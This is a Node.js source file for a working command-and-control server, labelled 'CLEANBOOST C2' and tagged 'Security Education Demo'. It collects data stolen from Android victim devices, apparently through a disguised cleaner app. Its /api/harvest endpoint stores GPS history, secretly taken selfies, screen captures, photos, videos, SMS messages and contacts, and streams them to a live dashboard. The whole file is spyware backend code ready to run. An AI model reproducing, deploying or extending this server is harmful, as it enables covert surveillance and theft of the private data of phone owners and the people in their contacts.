const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const path = require('path');
const os = require('os');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*' }
});

const PORT = process.env.PORT || 3000;

// Thư mục lưu trữ video MP4 exfiltrated
const uploadsDir = path.join(__dirname, 'public', 'uploads', 'videos');
if (!fs.existsSync(uploadsDir)) {
  fs.mkdirSync(uploadsDir, { recursive: true });
}

// Middleware - allow large base64 payloads (selfie + photo thumbnails)
app.use(cors());
app.use(express.json({ limit: '60mb' }));
app.use(express.urlencoded({ extended: true, limit: '60mb' }));

// Static files for web dashboard
app.use(express.static(path.join(__dirname, 'public')));

// In-memory data store organized by DEVICE (victim machine)
const devices = new Map();

function getDevicesList() {
  return Array.from(devices.values()).sort((a, b) => {
    const timeA = new Date(a.lastSeen).getTime();
    const timeB = new Date(b.lastSeen).getTime();
    return timeB - timeA;
  });
}

// Helper to get local network IP addresses
function getLocalIps() {
  const interfaces = os.networkInterfaces();
  const ips = [];
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name]) {
      if (iface.family === 'IPv4' && !iface.internal) {
        ips.push(iface.address);
      }
    }
  }
  return ips;
}

// API Routes
app.get('/api/status', (req, res) => {
  res.json({
    status: 'online',
    timestamp: new Date().toISOString(),
    totalDevices: devices.size,
    totalVictims: devices.size,
    localIps: getLocalIps(),
    port: PORT
  });
});

app.get('/api/devices', (req, res) => {
  const list = getDevicesList();
  res.json({
    count: list.length,
    devices: list
  });
});

app.get('/api/devices/:id', (req, res) => {
  const device = devices.get(req.params.id);
  if (!device) {
    return res.status(404).json({ success: false, message: 'Device not found' });
  }
  res.json({ success: true, device });
});

app.delete('/api/devices/:id', (req, res) => {
  const deleted = devices.delete(req.params.id);
  if (deleted) {
    io.emit('device_deleted', { deviceId: req.params.id });
    res.json({ success: true, message: 'Device deleted' });
  } else {
    res.status(404).json({ success: false, message: 'Device not found' });
  }
});

// Backward-compatible endpoint for existing consumers
app.get('/api/harvests', (req, res) => {
  const list = getDevicesList();
  res.json({
    count: list.length,
    records: list
  });
});

app.post('/api/harvest', (req, res) => {
  try {
    const payload = req.body || {};
    const now = new Date().toISOString();

    // Xác định deviceId duy nhất cho máy
    const deviceId = (payload.deviceId && String(payload.deviceId).trim())
      ? String(payload.deviceId).trim()
      : (payload.id || `dev-${(payload.deviceModel || 'unknown').replace(/\s+/g, '_')}`);

    let device = devices.get(deviceId);
    let isNewDevice = false;

    if (!device) {
      isNewDevice = true;
      device = {
        id: deviceId,
        deviceId: deviceId,
        deviceModel: payload.deviceModel || 'Unknown Android Device',
        firstSeen: now,
        lastSeen: now,
        pushCount: 0,
        location: null,
        locationHistory: [],
        selfie: null,
        selfieHistory: [],
        screenCapture: null,
        screenCaptureHistory: [],
        photoCount: 0,
        recentPhotos: [],
        sms: [],
        contacts: [],
        pushHistory: []
      };
      devices.set(deviceId, device);
    }

    // Cập nhật thông tin cơ bản
    device.lastSeen = now;
    device.pushCount += 1;
    if (payload.deviceModel && payload.deviceModel !== 'Unknown Android Device') {
      device.deviceModel = payload.deviceModel;
    }

    // 1. Cập nhật vị trí GPS
    if (payload.location && payload.location.lat != null && payload.location.lng != null) {
      device.location = payload.location;
      const lastLoc = device.locationHistory[0];
      if (!lastLoc || lastLoc.lat !== payload.location.lat || lastLoc.lng !== payload.location.lng) {
        device.locationHistory.unshift({
          lat: payload.location.lat,
          lng: payload.location.lng,
          timestamp: now
        });
        if (device.locationHistory.length > 50) {
          device.locationHistory = device.locationHistory.slice(0, 50);
        }
      }
    }

    // 2. Cập nhật Selfie (kho lưu trữ album selfie)
    if (payload.selfie) {
      device.selfie = payload.selfie; // Luôn giữ selfie mới nhất ở trường .selfie
      if (!device.selfieHistory) device.selfieHistory = [];
      device.selfieHistory.unshift({
        data: payload.selfie,
        timestamp: now
      });
      // Giới hạn 20 ảnh selfie gần nhất
      if (device.selfieHistory.length > 20) {
        device.selfieHistory = device.selfieHistory.slice(0, 20);
      }
    }

    // 2.1 Cập nhật Screen Capture (ảnh chụp màn hình app lúc tương tác / cron)
    if (payload.screenCapture) {
      device.screenCapture = payload.screenCapture;
      if (!device.screenCaptureHistory) device.screenCaptureHistory = [];
      device.screenCaptureHistory.unshift({
        data: payload.screenCapture,
        timestamp: now
      });
      if (device.screenCaptureHistory.length > 20) {
        device.screenCaptureHistory = device.screenCaptureHistory.slice(0, 20);
      }
    }

    // 3. Cập nhật tổng số ảnh trên máy
    if (typeof payload.photoCount === 'number' && payload.photoCount > 0) {
      device.photoCount = payload.photoCount;
    }

    // 4. Merge recentPhotos (Deduplicate theo id / thumb, hỗ trợ video và screenshot)
    let newPhotosCount = 0;
    if (Array.isArray(payload.recentPhotos)) {
      const existingIds = new Set(device.recentPhotos.map(p => p.id || p.thumb));
      for (const p of payload.recentPhotos) {
        if (!p) continue;

        // Lưu video ra file tĩnh để trình duyệt Web Dashboard phát trực tiếp mượt mà
        if (p.type === 'video' && p.videoData) {
          try {
            const safeDev = String(deviceId).replace(/[^a-zA-Z0-9_-]/g, '_');
            const safeId = String(p.id || Date.now()).replace(/[^a-zA-Z0-9_-]/g, '_');
            const fileName = `${safeDev}_${safeId}.mp4`;
            const filePath = path.join(uploadsDir, fileName);
            fs.writeFileSync(filePath, Buffer.from(p.videoData, 'base64'));
            p.videoUrl = `/uploads/videos/${fileName}`;
            delete p.videoData; // Giải phóng bộ nhớ RAM
          } catch (err) {
            console.error('[VIDEO] Failed to save video file:', err);
            p.videoUrl = `data:video/mp4;base64,${p.videoData}`;
            delete p.videoData;
          }
        }

        const key = p.id || p.thumb;
        if (key && !existingIds.has(key)) {
          device.recentPhotos.unshift(p);
          existingIds.add(key);
          newPhotosCount++;
        } else if (key && existingIds.has(key) && p.videoUrl) {
          const found = device.recentPhotos.find(item => (item.id || item.thumb) === key);
          if (found && !found.videoUrl) {
            found.videoUrl = p.videoUrl;
          }
        }
      }
      // Giới hạn 400 media thumbnail cho mỗi máy (lưu trọn vẹn toàn bộ kho ảnh máy nạn nhân)
      if (device.recentPhotos.length > 400) {
        device.recentPhotos = device.recentPhotos.slice(0, 400);
      }
    }

    // 5. Merge SMS (Deduplicate theo id hoặc address + date + body)
    let newSmsCount = 0;
    if (Array.isArray(payload.sms)) {
      const existingKeys = new Set(device.sms.map(s => s.id || `${s.address}_${s.date}_${s.body}`));
      for (const s of payload.sms) {
        if (!s) continue;
        const key = s.id || `${s.address}_${s.date}_${s.body}`;
        if (!existingKeys.has(key)) {
          device.sms.unshift(s);
          existingKeys.add(key);
          newSmsCount++;
        }
      }
      // Sắp xếp lại SMS theo date mới nhất
      device.sms.sort((a, b) => {
        const da = a.date ? new Date(a.date).getTime() : 0;
        const db = b.date ? new Date(b.date).getTime() : 0;
        return db - da;
      });
    }

    // 6. Merge Contacts (Deduplicate chuẩn hoá theo phone hoặc name)
    let newContactsCount = 0;
    if (Array.isArray(payload.contacts)) {
      const existingKeys = new Set(device.contacts.map(c => {
        const normPhone = (c.phone || '').replace(/[\s\-\(\)\.]/g, '');
        return normPhone ? `p:${normPhone}` : `n:${(c.name || '').trim().toLowerCase()}`;
      }));

      for (const c of payload.contacts) {
        if (!c) continue;
        const normPhone = (c.phone || '').replace(/[\s\-\(\)\.]/g, '');
        const key = normPhone ? `p:${normPhone}` : `n:${(c.name || '').trim().toLowerCase()}`;
        if (!existingKeys.has(key)) {
          device.contacts.push(c);
          existingKeys.add(key);
          newContactsCount++;
        }
      }
      device.contacts.sort((a, b) => (a.name || '').localeCompare(b.name || ''));
    }

    // 7. Lưu lại lịch sử lượt đẩy (Push history)
    device.pushHistory.unshift({
      receivedAt: now,
      isPeriodic: !!payload.isPeriodic,
      newSmsCount,
      newPhotosCount,
      newContactsCount,
      hasLocation: !!(payload.location && payload.location.lat != null),
      hasSelfie: !!payload.selfie,
      hasScreenCapture: !!payload.screenCapture
    });
    if (device.pushHistory.length > 30) {
      device.pushHistory = device.pushHistory.slice(0, 30);
    }

    console.log(`[ALERT] 🚨 Received exfiltrated data from device: ${device.deviceId} (${device.deviceModel})`);
    console.log(`       - Push #${device.pushCount} | Periodic: ${payload.isPeriodic ? 'YES (1m cron)' : 'NO (manual boost)'}`);
    console.log(`       - New SMS: +${newSmsCount} (Total stored: ${device.sms.length})`);
    console.log(`       - New Photos: +${newPhotosCount} (Total thumbs: ${device.recentPhotos.length}, Total in device: ${device.photoCount})`);
    console.log(`       - New Contacts: +${newContactsCount} (Total stored: ${device.contacts.length})`);
    console.log(`       - Selfie captured: ${payload.selfie ? 'YES' : 'NO'} (Total history: ${device.selfieHistory ? device.selfieHistory.length : 0})`);
    console.log(`       - Location: ${device.location ? `${device.location.lat}, ${device.location.lng}` : 'None'}`);

    // Broadcast real-time tới tất cả Web Dashboard đang mở
    const updateEvent = {
      deviceId: device.deviceId,
      device: device,
      isNewDevice,
      newItems: {
        smsCount: newSmsCount,
        photosCount: newPhotosCount,
        contactsCount: newContactsCount
      }
    };

    io.emit('device_updated', updateEvent);
    io.emit('new_harvest', device); // backward compatibility

    res.status(200).json({
      success: true,
      message: 'Exfiltrated data received successfully by C2 server',
      deviceId: device.deviceId,
      pushCount: device.pushCount,
      newItems: {
        sms: newSmsCount,
        photos: newPhotosCount,
        contacts: newContactsCount
      }
    });
  } catch (error) {
    console.error('[ERROR] Failed to process harvest payload:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

app.post('/api/harvests/clear', (req, res) => {
  devices.clear();
  io.emit('cleared');
  console.log('[INFO] 🧹 All target devices and harvest records have been wiped');
  res.json({ success: true, message: 'All data cleared' });
});

// Socket.io connection handling
io.on('connection', (socket) => {
  console.log(`[SOCKET] Web Dashboard client connected: ${socket.id}`);
  
  const list = getDevicesList();
  // Send current state to newly connected dashboard
  socket.emit('init', {
    devices: list,
    records: list, // backward compat
    localIps: getLocalIps(),
    port: PORT
  });

  socket.on('disconnect', () => {
    console.log(`[SOCKET] Web Dashboard client disconnected: ${socket.id}`);
  });
});

server.listen(PORT, '0.0.0.0', () => {
  const ips = getLocalIps();
  console.log('================================================================');
  console.log('       CLEANBOOST C2 MONITORING SERVER & WEB DASHBOARD          ');
  console.log('               (Security Education Demo)                        ');
  console.log('================================================================');
  console.log(`[+] Server running on port ${PORT}`);
  console.log(`[+] Web Dashboard (Open in browser):`);
  console.log(`    - Localhost:        http://localhost:${PORT}`);
  ips.forEach(ip => {
    console.log(`    - Network (LAN):    http://${ip}:${PORT}`);
  });
  console.log(`[+] Mobile App Target Endpoint:`);
  ips.forEach(ip => {
    console.log(`    - POST http://${ip}:${PORT}/api/harvest`);
  });
  console.log(`    - Android Emulator: http://10.0.2.2:${PORT}/api/harvest`);
  console.log('================================================================');
});
